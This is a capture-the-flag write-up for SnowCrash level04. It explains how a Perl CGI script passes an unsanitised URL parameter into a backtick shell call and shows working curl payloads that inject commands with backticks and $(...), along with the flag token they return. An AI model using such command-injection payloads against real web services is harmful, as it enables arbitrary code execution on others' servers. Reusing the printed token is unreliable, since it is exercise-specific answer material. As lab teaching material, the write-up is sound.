level04@SnowCrash:~$ curl 'http://localhost:4747/level04.pl?x=`getflag`'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
level04@SnowCrash:~$ curl 'http://localhost:4747/level04.pl?x=$(getflag)'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap

The Perl script level04.pl uses backticks (`) to execute a shell command. It takes the user input from the URL parameter x and inserts it directly into an echo command without any sanitization.

Vulnerable Code Snippet:

Perl
$y = param("x");
print `echo $y 2>&1`;
Because the input $y is not filtered, a user can inject shell metacharacters to execute arbitrary commands with the privileges of the script owner (which, in this case, has the permissions to run getflag).

2. Exploitation Methods
Both commands below achieve the same goal: they force the shell to execute getflag and return the output to the HTTP response.

Method A: Backticks Injection
Bash
curl 'http://localhost:4747/level04.pl?x=`getflag`'
How it works: In a shell environment, text wrapped in backticks (`command`) is executed immediately.

Resulting Command: The server executes echo getflag``. The shell runs getflag first, then `echo` prints the result.

Method B: Subshell Injection
Bash
curl 'http://localhost:4747/level04.pl?x=$(getflag)'
How it works: The $(command) syntax is the modern version of backticks. It creates a subshell, executes the command inside, and replaces the expression with the command's output.

Resulting Command: The server executes echo $(getflag).

3. Why 'Quotes' Matter
In both curl commands, single quotes ('...') are used around the URL.

This ensures that your local terminal does not try to execute getflag.

The raw string is sent to the server, which then interprets the backticks or the dollar sign.
